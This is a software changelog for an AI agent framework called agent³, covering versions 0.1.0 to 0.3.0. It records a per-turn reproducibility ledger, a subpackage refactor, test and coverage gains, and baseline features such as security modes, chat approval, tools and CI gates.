## 0.3.0 (2026-12-30)

Observability & reproducibility (P2 #1).

- `infra/ledger.py`: per-turn manifest — `commit` (git HEAD), `dirty`, `model`, `security`, `memory_bank`,
  `prompt_sha256`, `harness_sha256`, tokens, `cost_cny`, `elapsed_s`, `tool_calls`, `messages`, `python`, `ts`.
  Appended to `<output>/ledger.jsonl` and mirrored to `<session>/manifest.json`; failures never break a turn.
- `TurnEngine` writes the manifest each turn; `obs` `turn` events gained `tool_calls`.
- New CLI: `agent3 trace [--output DIR] [--session KEY] [--limit N] [--json]`.
- Tests: `tests/test_ledger.py` (digests, turn→ledger/manifest, summarize, trace CLI) — 93 passed, coverage 70.83%.


## 0.2.0 (2026-12-30)

P1 structure refactor — flat single package → subpackages; CLI split; coverage 64% → 70%.

### Structure
- `agent3.core` (substrate, surface, security, hooks, turn_engine, llm)
- `agent3.infra` (config, http, store, obs)
- `agent3.channels` (gateway, a2a, a2aclient, approval, media)
- `agent3.tools` (webtools, browser, vision, tts, imagegen, mcp, sessions, cron, memory)
- `agent3.bench` (bench, evals, proposer, proposer_llm)
- `agent3.cli` package: `__init__` (thin dispatcher, lazy subcommand import), `agent` (ask/chat),
  `serve` (gateway/a2a/cron/memory), `bench` (demo/run/eval), `common` (make_approver).
- All internal imports are package-relative; public entry point (`agent3.cli:main`) unchanged.

### Tests / quality
- New tests: memory (client monkeypatched), eval adapter (grading/deliverables), LlmProposer (stubbed agent),
  CLI dispatch (cron/memory/gateway dry-run); package gate test now scans subpackages (rglob).
- 88 tests passed; coverage 70.19%; CI gate raised to 68%.


## 0.1.0 (2026-12-30)

First "engineering baseline" release of agent³ (Harness² × deepagents).

### Runtime / capabilities
- deepagents substrate with editable harness (`surface.py`), 4 security modes (`off`/`standard`/`strict`/`system`)
  and chat approval over IM (`/approve` / `/deny`).
- IM gateway (octop-gateway; QQ verified), A2A v1.0 server *and* client, cron store + loop, Hindsight memory.
- Tools: web (Baidu MCP), browser (Playwright), vision, TTS (edge-tts), image generation (sensenova),
  session search, MCP client.
- Workspace hooks (`hooks.json` command hooks) and Python plugins (`plugin/*.py`) executed inside the tool loop,
  with the security middleware kept outermost.

### Engineering (P0)
- `config.py` (paths/env/YAML + validated `GatewayConfig` + security-mode check) — no hard-coded Hermes paths.
- `http.py` unified HTTP client (timeouts, retries with backoff, no POST retry by default, `HttpError`).
- `store.py` session persistence: `messages.jsonl` (full LangChain history incl. tool calls), locked
  `transcript.jsonl`, atomic `session.json`, pruning by age.
- `obs.py` per-session structured events (`events.jsonl`: turn/tool/hook/approval).
- `gateway.py` split: `turn_engine.py` (TurnEngine), `approval.py`, `media.py`; per-session turn lock.
- Tooling: `AGENTS.md` rules, `.githooks/pre-commit` (pytest + ruff + secret scan), GitHub Actions CI with
  coverage gate (60%), `requirements.lock.txt`, packaging/import gate tests, repo cleanup (generated artifacts untracked).
